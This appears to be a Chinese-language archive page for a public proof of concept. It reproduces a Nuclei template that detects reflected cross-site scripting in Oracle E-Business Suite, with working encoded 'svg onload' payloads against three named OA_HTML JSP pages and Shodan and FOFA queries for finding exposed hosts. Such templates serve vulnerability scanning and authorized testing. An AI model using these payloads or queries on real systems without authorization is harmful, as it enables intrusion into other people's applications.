---
title: 'oracle-ebs-xss: Oracle E-Business Suite - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: oracle
product: Oracle E-Business Suite
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/oracle/oracle-ebs-xss.yaml
biupoc_url: https://poc.biu.life/ti/4CExsMC2dZWyod_mxsyhem0iwGSNJ8aXt2A4qFKKhCnRYMwOK7pKoVXf0eiTg0LQSXwjsOFO_3UL6PH_Vlu3BBO6K9YY-JMS8MuYOh_f6Nw
references:
- https://onapsis.com/security-advisories/multiple-oracle-e-business-suite-cross-site-scripting-xss/
- https://onapsis.com/security-advisories/oracle-e-business-suite-cross-site-scripting-xss-cve-2016-3438/
- https://onapsis.com/security-advisories/oracle-e-business-suite-multiple-xss/
- https://www.integrigy.com/sites/default/files/Integrigy%20Oracle%20EBS%20Web%20Security%20Vulnerabilities%20Examined.pdf
- https://onapsis.com/security-advisories/oracle-e-business-suite-cross-site-scripting-xss-cve-2016-3436/
- https://www.oracle.com/security-alerts/alert-cve-2025-61882.html
- https://nvd.nist.gov/vuln/detail/CVE-2013-2955
- https://www.juniper.net/us/en/threatlabs/ips-signatures/detail.HTTP:ORACLE:EBUIS-SUITE-CAL-XSS.html
- https://isc.sans.edu/diary/32346
- https://www.sentinelone.com/vulnerability-database/cve-2026-21943/
- https://docs.oracle.com/en/database/oracle/application-express/21.2/htmdb/cross-site-scripting-protection.html
- https://blackhat.com/docs/us-16/materials/us-16-Litchfield-Hackproofing-Oracle-eBusiness-Suite-wp-4.pdf
---

# oracle-ebs-xss: Oracle E-Business Suite - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/4CExsMC2dZWyod_mxsyhem0iwGSNJ8aXt2A4qFKKhCnRYMwOK7pKoVXf0eiTg0LQSXwjsOFO_3UL6PH_Vlu3BBO6K9YY-JMS8MuYOh_f6Nw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Oracle E-Business Suite
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Oracle E-Business Suite is vulnerable to Cross Site Scripting.

## PoC

```yaml
id: oracle-ebs-xss

info:
  name: Oracle E-Business Suite - Cross-Site Scripting
  author: dhiyaneshDk
  severity: medium
  description: Oracle E-Business Suite is vulnerable to Cross Site Scripting.
  reference:
    - https://www.blackhat.com/docs/us-16/materials/us-16-Litchfield-Hackproofing-Oracle-eBusiness-Suite.pdf
    - http://www.davidlitchfield.com/AssessingOraclee-BusinessSuite11i.pdf
  classification:
    cwe-id: CWE-79,CWE-83
  metadata:
    max-request: 3
    shodan-query: html:"OA_HTML"
    fofa-query: body="OA_HTML"
  tags: oracle,xss,ebs,vuln

flow: http(1) && http(2)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    redirects: true
    matchers:
      - type: word
        part: response
        words:
          - "OA_HTML"
        internal: true

  - method: GET
    path:
      - "{{BaseURL}}/OA_HTML/jtfLOVInProcess.jsp%3FAAA%3DAAAAAAAAAA%27%22%3E%3Csvg%2Fonload%3Dalert('{{randstr}}')%3E"
      - "{{BaseURL}}/OA_HTML/oksAutoRenewalHelp.jsp%3Fthanks%3D%27%22%3E%3Csvg%2Fonload%3Dalert('{{randstr}}')%3E"
      - "{{BaseURL}}/OA_HTML/ieuiMeetingErrorDisplay.jsp%3FErrCode%3D%27%22%3E%3Csvg%2Fonload%3Dalert('{{randstr}}')%3E"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "<svg/onload=alert('{{randstr}}')>"

      - type: status
        status:
          - 200

      - type: word
        part: header
        words:
          - "text/html"
# digest: 4b0a00483046022100a2aa2587880fa97f4a960167d93d3d1a673c0bb3171773741cff56d216f5c7980221008fd8678f25728f5ea2cca7a83bc24aa8db04ccef0aa000fa4b69fe521a4c9b49:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_oracle-ebs-xss-oracle-e-business-suite-cross-site-scripting.yaml`](../../pocs/2025/2025_oracle-ebs-xss-oracle-e-business-suite-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/oracle/oracle-ebs-xss.yaml
- https://onapsis.com/security-advisories/multiple-oracle-e-business-suite-cross-site-scripting-xss/
- https://onapsis.com/security-advisories/oracle-e-business-suite-cross-site-scripting-xss-cve-2016-3438/
- https://onapsis.com/security-advisories/oracle-e-business-suite-multiple-xss/
- https://www.integrigy.com/sites/default/files/Integrigy%20Oracle%20EBS%20Web%20Security%20Vulnerabilities%20Examined.pdf
- https://onapsis.com/security-advisories/oracle-e-business-suite-cross-site-scripting-xss-cve-2016-3436/
- https://www.oracle.com/security-alerts/alert-cve-2025-61882.html
- https://nvd.nist.gov/vuln/detail/CVE-2013-2955
- https://www.juniper.net/us/en/threatlabs/ips-signatures/detail.HTTP:ORACLE:EBUIS-SUITE-CAL-XSS.html
- https://isc.sans.edu/diary/32346
- https://www.sentinelone.com/vulnerability-database/cve-2026-21943/
- https://docs.oracle.com/en/database/oracle/application-express/21.2/htmdb/cross-site-scripting-protection.html
- https://blackhat.com/docs/us-16/materials/us-16-Litchfield-Hackproofing-Oracle-eBusiness-Suite-wp-4.pdf
